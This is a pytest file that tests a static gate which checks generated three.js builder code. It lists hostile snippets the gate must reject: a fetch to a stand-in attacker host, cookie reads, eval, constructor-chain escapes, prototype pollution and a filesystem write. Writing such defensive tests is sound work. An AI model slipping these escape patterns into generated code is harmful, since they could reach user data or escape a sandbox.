import pytest

from loomform.codegen import gates

GOOD = """export function build(THREE) {
  const root = new THREE.Group();
  const mat = new THREE.MeshStandardMaterial({ color: 0xa0723c, roughness: 0.8 });
  for (let i = 0; i < 5; i++) {
    const m = new THREE.Mesh(new THREE.BoxGeometry(1, 0.1, 1), mat);
    m.position.y = i * 0.15;
    root.add(m);
  }
  return root;
}"""


def wrap(body: str) -> str:
    return "export function build(THREE) {\n  const root = new THREE.Group();\n" + body + "\n  return root;\n}"


def test_a_plain_builder_passes():
    r = gates.check(GOOD)
    assert r.ok, r.errors
    assert r.stats["mesh_sites"] == 5


@pytest.mark.parametrize("body,fragment", [
    ("fetch('https://evil.example/x');", "fetch"),
    ("window.location = 'x';", "window"),
    ("document.cookie;", "document"),
    ("eval('1');", "eval"),
    ("const f = new Function('return 1'); ", "only `new THREE"),
    ("new THREE.Mesh().constructor.constructor('return 1')();", "constructor"),
    ("const k = 'con' + 'structor'; root[k];", "inside [ ]"),
    ("root['constructor'];", "inside [ ]"),
    ("globalThis.x = 1;", "globalThis"),
    ("self.postMessage('x');", "self"),
    ("const a = () => 1;", "ArrowFunctionExpression"),
    ("function g() {}", "FunctionDeclaration"),
    ("while (true) {}", "WhileStatement"),
    ("for (;;) {}", "loops must look like"),
    ("for (let i = 0; i < 100000; i++) { root.add(new THREE.Group()); }", "at most"),
    ("for (let i = 0; i < 20; i++) { for (let j = 0; j < 20; j++) { for (let k = 0; k < 20; k++) { root.add(new THREE.Group()); } } }", "nested loops"),
    ("for (let i = 0; i < 60; i++) { for (let j = 0; j < 60; j++) { root.add(new THREE.Mesh()); } }", "more than 2000 meshes"),
    ("const s = new THREE.SphereGeometry(1, 100000, 100000);", "too large"),
    ("import('x');", "not allowed"),
    ("const { a } = root;", "destructuring"),
    ("root.add(new THREE.Script());", "only `new THREE"),
    ("const t = `${root}`;", "TemplateLiteral"),
    ("const r = /a/;", "regular"),
    ("Math.random();", "Math.random"),
    ("const x = Object.keys(root);", "Object"),
    ("setTimeout(() => 1, 1);", "setTimeout"),
    ("root.userData.__proto__ = {};", "__proto__"),
    ("const o = { ['a']: 1 };", "plain names"),
    ("typeof root;", "operator"),
    ("delete root.x;", "operator"),
    ("with (root) { x; }", "with statement"),
    ("try { } catch (e) { }", "TryStatement"),
    ("const x = undefinedThing;", "not defined"),
])
def test_hostile_or_unusual_code_is_refused(body, fragment):
    r = gates.check(wrap("  const probe = new THREE.Mesh();\n  " + body))
    assert not r.ok
    assert any(fragment in e for e in r.errors), r.errors


@pytest.mark.parametrize("code", [
    "alert(1)",
    "export default function build(THREE) { return new THREE.Group(); }",
    "export function build() { return 1; }",
    "export function build(THREE) { return new THREE.Group(); }\nfetch('x');",
    "export async function build(THREE) { return new THREE.Group(); }",
    "export function* build(THREE) { yield 1; }",
    "export function build(THREE) {",
    "",
    "import x from 'y';\nexport function build(THREE) { return 1; }",
])
def test_wrong_shape_or_syntax_is_refused(code):
    assert not gates.check(code).ok


def test_size_and_line_limits_and_empty_models():
    assert not gates.check(GOOD + "\n" + "// x" * 9000).ok
    assert not gates.check(GOOD + "\n" * 800).ok
    assert any("never creates a mesh" in e for e in gates.check("export function build(THREE) { const root = new THREE.Group(); return root; }").errors)
    assert any("return root" in e for e in gates.check("export function build(THREE) { const root = new THREE.Group(); root.add(new THREE.Mesh()); }").errors)


def test_the_gate_reads_code_it_never_runs(tmp_path):
    marker = tmp_path / "ran"
    nasty = f"export function build(THREE) {{ const root = new THREE.Group(); root.add(new THREE.Mesh()); require('fs').writeFileSync('{marker}', 'x'); return root; }}"
    assert not gates.check(nasty).ok and not marker.exists()


def test_extremely_deep_expressions_are_refused_not_crashed():
    chain = "export function build(THREE) { const root = new THREE.Group(); root.add(new THREE.Mesh()); const x = " + "1+" * 2500 + "1; return root; }"
    r = gates.check(chain)
    assert not r.ok and any("deeply" in e or "parse" in e for e in r.errors)
    parens = chain.replace("1+" * 2500, "(" * 3000).replace("1; return", "1" + ")" * 3000 + "; return")
    assert not gates.check(parens).ok
